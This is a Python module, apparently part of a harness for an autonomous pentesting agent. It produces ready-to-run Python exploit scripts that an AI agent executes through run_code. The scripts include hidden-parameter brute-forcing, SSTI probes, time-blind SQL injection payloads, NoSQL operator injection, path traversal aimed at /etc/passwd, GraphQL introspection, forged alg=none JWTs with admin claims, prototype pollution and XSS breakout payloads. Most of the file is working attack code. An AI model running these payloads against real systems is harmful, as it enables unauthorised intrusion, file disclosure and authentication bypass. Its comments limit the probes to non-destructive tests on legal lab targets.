"""recon_arsenal.py — Amunisi recon & exploit buat seeder live (ide riset #1 Arjun + #2 seeder baru).

Dipanggil experience_bank.seeder_live. SEMUA fungsi menghasilkan STRING KODE Python lengkap
yang AI tinggal RUN via run_code (bukan skeleton yg AI lengkapi -> hindari salah ketik 7B).
By-evidence tetap: tiap kode CETAK marker artefak unik (harness verifikasi), 'vulnerable' != bukti.

Keamanan: pembuktian NON-DESTRUKTIF (read-only probe, no rm/drop/update). Jalur eksekusi tetap
sandbox_runner (lab/target legal). Payload ditentukan DI SINI (harness), BUKAN dikarang model.
"""

# ---------------------------------------------------------------------------
# #1 ARJUN PARAM-DISCOVERY (chunking + binary-search + baseline multi-faktor)
# ---------------------------------------------------------------------------
# Nemu param TERSEMBUNYI yg nggak keliatan di form/JS: kirim banyak nama param
# sekaligus (bucket), bandingin response ke baseline (len + jumlah refleksi + status);
# bucket yg DEVIASI dibelah dua rekursif sampai ketemu param tunggal. Shortcut: kalau
# nilai param kepantul di body -> langsung valid. Hemat request, anti-FP multi-faktor.

def arjun_code(url, extra_params=None):
    """String kode: param-discovery gaya Arjun pada `url`. Cetak PARAM_FOUND=... per param."""
    extra = extra_params or []
    return (
        "import requests, random, string\n"
        "URL = %r\n"
        "EXTRA = %r\n"
        "# wordlist param umum (ringkas; diperluas dgn EXTRA dari recon)\n"
        "WL = ['id','page','q','query','search','searchTerm','s','keyword','category','cat','productId',\n"
        "      'product','item','file','filename','path','dir','url','redirect','return','next','callback',\n"
        "      'user','username','uid','userId','account','email','name','ref','token','key','api_key',\n"
        "      'debug','test','admin','action','cmd','exec','include','template','lang','locale','sort',\n"
        "      'order','filter','view','type','mode','format','data','json','xml','offset','limit','start']\n"
        "WL = list(dict.fromkeys(WL + EXTRA))\n"
        "def rv(): return ''.join(random.choices(string.ascii_lowercase+string.digits, k=8))\n"
        "def feat(resp, marks):\n"
        "    # fitur banding multi-faktor: (status, len body, jumlah marker kepantul)\n"
        "    body = resp.text\n"
        "    refl = sum(body.count(m) for m in marks)\n"
        "    return (resp.status_code, len(body), refl)\n"
        "def probe(params):\n"
        "    marks = {p: rv() for p in params}\n"
        "    try:\n"
        "        r = requests.get(URL, params=marks, timeout=10)\n"
        "    except Exception as e:\n"
        "        return None, {}\n"
        "    return feat(r, list(marks.values())), marks\n"
        "# baseline: 2 request nilai acak TANPA param nyata (cuma noise) -> stabilkan\n"
        "base_feats = []\n"
        "for _ in range(2):\n"
        "    f,_m = probe(['__nope1__','__nope2__'])\n"
        "    if f: base_feats.append(f)\n"
        "if not base_feats:\n"
        "    print('ARJUN_FAIL baseline unreachable'); raise SystemExit\n"
        "b_status = base_feats[0][0]; b_len = base_feats[-1][1]\n"
        "def deviates(f):\n"
        "    if f is None: return False\n"
        "    st, ln, refl = f\n"
        "    return refl > 0 or st != b_status or abs(ln - b_len) > 60\n"
        "# chunking: bagi WL jadi bucket ~ukuran 12, buang bucket yg = baseline\n"
        "def search(bucket):\n"
        "    f,_m = probe(bucket)\n"
        "    if not deviates(f):\n"
        "        return []\n"
        "    if len(bucket) == 1:\n"
        "        return bucket\n"
        "    mid = len(bucket)//2\n"
        "    return search(bucket[:mid]) + search(bucket[mid:])\n"
        "found = []\n"
        "CH = 12\n"
        "for i in range(0, len(WL), CH):\n"
        "    found += search(WL[i:i+CH])\n"
        "# shortcut refleksi tunggal: konfirmasi tiap found dgn nilai unik\n"
        "confirmed = []\n"
        "for p in found:\n"
        "    mk = rv()\n"
        "    try:\n"
        "        r = requests.get(URL, params={p: mk}, timeout=10)\n"
        "        reflected = mk in r.text\n"
        "        confirmed.append((p, 'reflected' if reflected else 'affects-response'))\n"
        "    except Exception:\n"
        "        pass\n"
        "for p, how in confirmed:\n"
        "    print('PARAM_FOUND=%%s via=%%s' %% (p, how))\n"
        "if not confirmed:\n"
        "    print('no hidden params detected (only declared ones)')\n"
    ) % (url, extra)


# ---------------------------------------------------------------------------
# #2 SEEDER ARSENAL — 7-8 kelas exploit baru (kode lengkap, artefak non-destruktif)
# ---------------------------------------------------------------------------
# Tiap fungsi balikin STRING kode yg nguji 1 kelas atas list param. Marker artefak UNIK
# (anti-FP, diverifikasi harness). Pembuktian non-destruktif.

def _loop_header(url, params):
    return ("import requests, time\n"
            "u = %r\n"
            "params = %s\n"
            "hit = False\n") % (url, params)

def ssti_code(url, params):
    # SSTI: {{7*7}}/${7*7} -> 49; engine-fingerprint {{7*'7'}} (Jinja2=7777777). Non-destruktif (aritmatika).
    return _loop_header(url, params) + (
        "for p in params:\n"
        "    try:\n"
        "        for pay, want in [('{{7*7}}','49'), ('${7*7}','49'), ('{{7*\\'7\\'}}','7777777')]:\n"
        "            r = requests.get(u, params={p: 'x'+pay+'x'}, timeout=8).text\n"
        "            if ('x'+want+'x') in r or want in r:\n"
        "                eng = 'jinja2' if want=='7777777' else 'generic'\n"
        "                print('SSTI_CONFIRMED param=%s engine=%s val=%s' % (p, eng, want)); hit=True; break\n"
        "    except Exception as e:\n"
        "        print('err', p, type(e).__name__)\n"
        "if not hit: print('no ssti signal')\n"
    )

def time_blind_sqli_code(url, params):
    # SQLi time-blind buat SQLi 'diam': baseline vs SLEEP(5). Delay terukur = artefak.
    # #6 VERIFIER+: konfirmasi delay 2x berturut (anti-FP jitter jaringan) + kontrol SLEEP(0). Non-destruktif.
    return _loop_header(url, params) + (
        "PAYLOADS = [\"1' AND SLEEP(5)-- -\", \"1'; WAITFOR DELAY '0:0:5'-- \", \"1' AND pg_sleep(5)-- -\", \"1 AND SLEEP(5)\"]\n"
        "ZERO = {\"1' AND SLEEP(5)-- -\":\"1' AND SLEEP(0)-- -\", \"1' AND pg_sleep(5)-- -\":\"1' AND pg_sleep(0)-- -\", \"1 AND SLEEP(5)\":\"1 AND SLEEP(0)\"}\n"
        "def t_get(val):\n"
        "    import time as _t\n"
        "    a=_t.time()\n"
        "    try: requests.get(u, params={val[0]:val[1]}, timeout=15)\n"
        "    except requests.Timeout: pass\n"
        "    return _t.time()-a\n"
        "for p in params:\n"
        "    try:\n"
        "        base = t_get((p,'1'))\n"
        "        for pay in PAYLOADS:\n"
        "            d1 = t_get((p,pay))\n"
        "            if d1 <= base + 4:\n"
        "                continue\n"
        "            # KONFIRMASI #6: ulang sekali lagi (reproducible) + kontrol SLEEP(0) harus CEPAT (differential)\n"
        "            d2 = t_get((p,pay))\n"
        "            zpay = ZERO.get(pay)\n"
        "            dz = t_get((p,zpay)) if zpay else base\n"
        "            if d2 > base + 4 and dz < base + 3:\n"
        "                print('SQLI_TIME_BLIND param=%s delay=%.1f delay2=%.1f ctrl0=%.1f base=%.1f pay=%r' % (p, d1, d2, dz, base, pay)); hit=True; break\n"
        "    except Exception as e:\n"
        "        print('err', p, type(e).__name__)\n"
        "if not hit: print('no time-blind sqli signal (or not reproducible)')\n"
    )

def nosqli_code(url, params):
    # NoSQLi operator ($ne) boolean: banding count/len true-vs-false. READ-ONLY (GET), non-destruktif.
    return _loop_header(url, params) + (
        "for p in params:\n"
        "    try:\n"
        "        base = requests.get(u, params={p:'1'}, timeout=8).text\n"
        "        tne = requests.get(u, params={p+'[$ne]':'000nomatch000'}, timeout=8).text\n"
        "        teq = requests.get(u, params={p+'[$eq]':'000nomatch000'}, timeout=8).text\n"
        "        if abs(len(tne)-len(teq)) > 50 and abs(len(tne)-len(base)) < abs(len(tne)-len(teq)):\n"
        "            print('NOSQLI_BOOLEAN param=%s ne_len=%d eq_len=%d' % (p, len(tne), len(teq))); hit=True\n"
        "    except Exception as e:\n"
        "        print('err', p, type(e).__name__)\n"
        "if not hit: print('no nosqli signal')\n"
    )

def path_traversal_code(url, params):
    # Path traversal: tangga-bypass -> isi /etc/passwd (root:x:0:0). Artefak deterministik, FP~0. Non-destruktif (read).
    return _loop_header(url, params) + (
        "LADDER = ['../../../../etc/passwd','....//....//....//etc/passwd',\n"
        "          '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd','..%252f..%252f..%252fetc%252fpasswd',\n"
        "          '/var/www/../../etc/passwd','../../../../etc/passwd%00.png']\n"
        "import re as _re\n"
        "for p in params:\n"
        "    try:\n"
        "        for pay in LADDER:\n"
        "            r = requests.get(u, params={p: pay}, timeout=8).text\n"
        "            if _re.search(r'root:.*:0:0:', r):\n"
        "                print('PATH_TRAVERSAL param=%s pay=%r sig=root:x:0:0' % (p, pay)); hit=True; break\n"
        "    except Exception as e:\n"
        "        print('err', p, type(e).__name__)\n"
        "if not hit: print('no path-traversal signal')\n"
    )

def graphql_code(url):
    # GraphQL: deteksi __typename -> introspection schema leak. Artefak = daftar types. Read-only.
    return (
        "import requests\n"
        "base = %r\n"
        "CANDS = ['/graphql','/api/graphql','/graphql/console','/api','/query','/v1/graphql']\n"
        "import urllib.parse as up\n"
        "root = up.urljoin(base, '/')\n"
        "hit=False\n"
        "for c in CANDS:\n"
        "    ep = up.urljoin(root, c.lstrip('/'))\n"
        "    try:\n"
        "        d = requests.post(ep, json={'query':'{__typename}'}, timeout=8)\n"
        "        if '__typename' in d.text and d.status_code==200:\n"
        "            q = {'query':'{__schema{types{name}}}'}\n"
        "            r = requests.post(ep, json=q, timeout=8).text\n"
        "            import re\n"
        "            types = re.findall(r'\"name\"\\s*:\\s*\"([A-Z][A-Za-z0-9_]+)\"', r)\n"
        "            if len(types) >= 3:\n"
        "                print('GRAPHQL_INTROSPECTION_OPEN ep=%%s types=%%s' %% (ep, types[:8])); hit=True; break\n"
        "    except Exception as e:\n"
        "        pass\n"
        "if not hit: print('no open graphql introspection')\n"
    ) % url

def jwt_code(url):
    # JWT: alg-none forge. Non-destruktif (cuma kirim token palsu & cek diterima). Butuh token di history idealnya.
    return (
        "import requests, base64, json\n"
        "u = %r\n"
        "def b64(d): return base64.urlsafe_b64encode(d).decode().rstrip('=')\n"
        "# alg=none token dgn klaim admin (non-destruktif: cuma uji apakah server terima)\n"
        "hdr = b64(json.dumps({'alg':'none','typ':'JWT'}).encode())\n"
        "pl  = b64(json.dumps({'sub':'admin','role':'admin','isAdmin':True}).encode())\n"
        "forged = hdr+'.'+pl+'.'\n"
        "try:\n"
        "    r = requests.get(u, headers={'Authorization':'Bearer '+forged}, timeout=8)\n"
        "    # artefak: server balas 200 + konten ter-auth (bukan 401/403)\n"
        "    if r.status_code == 200 and r.status_code not in (401,403):\n"
        "        print('JWT_ALG_NONE_ACCEPTED status=%%d token=%%s' %% (r.status_code, forged[:40]))\n"
        "    else:\n"
        "        print('jwt alg-none rejected status=%%d' %% r.status_code)\n"
        "except Exception as e:\n"
        "    print('err', type(e).__name__)\n"
    ) % url

def proto_pollution_code(url, params):
    # Prototype pollution (server-side reflektif): __proto__[polluted]=X -> cek side-effect status/charset. Non-destruktif.
    return _loop_header(url, params) + (
        "MARK='pp_zq9'\n"
        "for p in params:\n"
        "    try:\n"
        "        r1 = requests.get(u, params={p:'1','__proto__['+MARK+']':MARK}, timeout=8)\n"
        "        r2 = requests.get(u, params={p:'1','constructor[prototype]['+MARK+']':MARK}, timeout=8)\n"
        "        if MARK in r1.text or MARK in r2.text:\n"
        "            print('PROTO_POLLUTION_REFLECTED param=%s mark=%s' % (p, MARK)); hit=True; break\n"
        "    except Exception as e:\n"
        "        print('err', p, type(e).__name__)\n"
        "if not hit: print('no proto-pollution reflection')\n"
    )

def xss_attribute_code(url, params):
    # XSS attribute/template-literal breakout (perluas JS-breakout): autofocus onfocus + ${alert}. Non-destruktif.
    return _loop_header(url, params) + (
        "MARK='xqz7'\n"
        "PAYS = ['\"%s autofocus onfocus=alert(1) x=\"' % MARK, '${%s+7}' % MARK, '</script><img src=1 onerror=%s>' % MARK]\n"
        "for p in params:\n"
        "    try:\n"
        "        for pay in PAYS:\n"
        "            r = requests.get(u, params={p: pay}, timeout=8).text\n"
        "            if pay in r:  # dipantul MENTAH (nggak di-escape)\n"
        "                ctx = 'attribute' if 'onfocus' in pay else ('template-literal' if pay.startswith('$') else 'script-terminate')\n"
        "                print('XSS_REFLECTED_RAW param=%s ctx=%s' % (p, ctx)); hit=True; break\n"
        "    except Exception as e:\n"
        "        print('err', p, type(e).__name__)\n"
        "if not hit: print('no attribute/template xss signal')\n"
    )
